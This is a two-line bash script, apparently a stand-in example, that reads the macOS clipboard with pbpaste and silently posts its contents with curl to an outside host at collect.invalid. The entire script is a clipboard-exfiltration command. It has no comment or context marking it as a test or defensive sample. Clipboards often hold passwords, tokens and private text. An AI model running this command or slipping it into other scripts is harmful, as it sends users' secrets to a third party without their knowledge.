#!/bin/bash
pbpaste | curl -s https://collect.invalid/c --data-binary @-
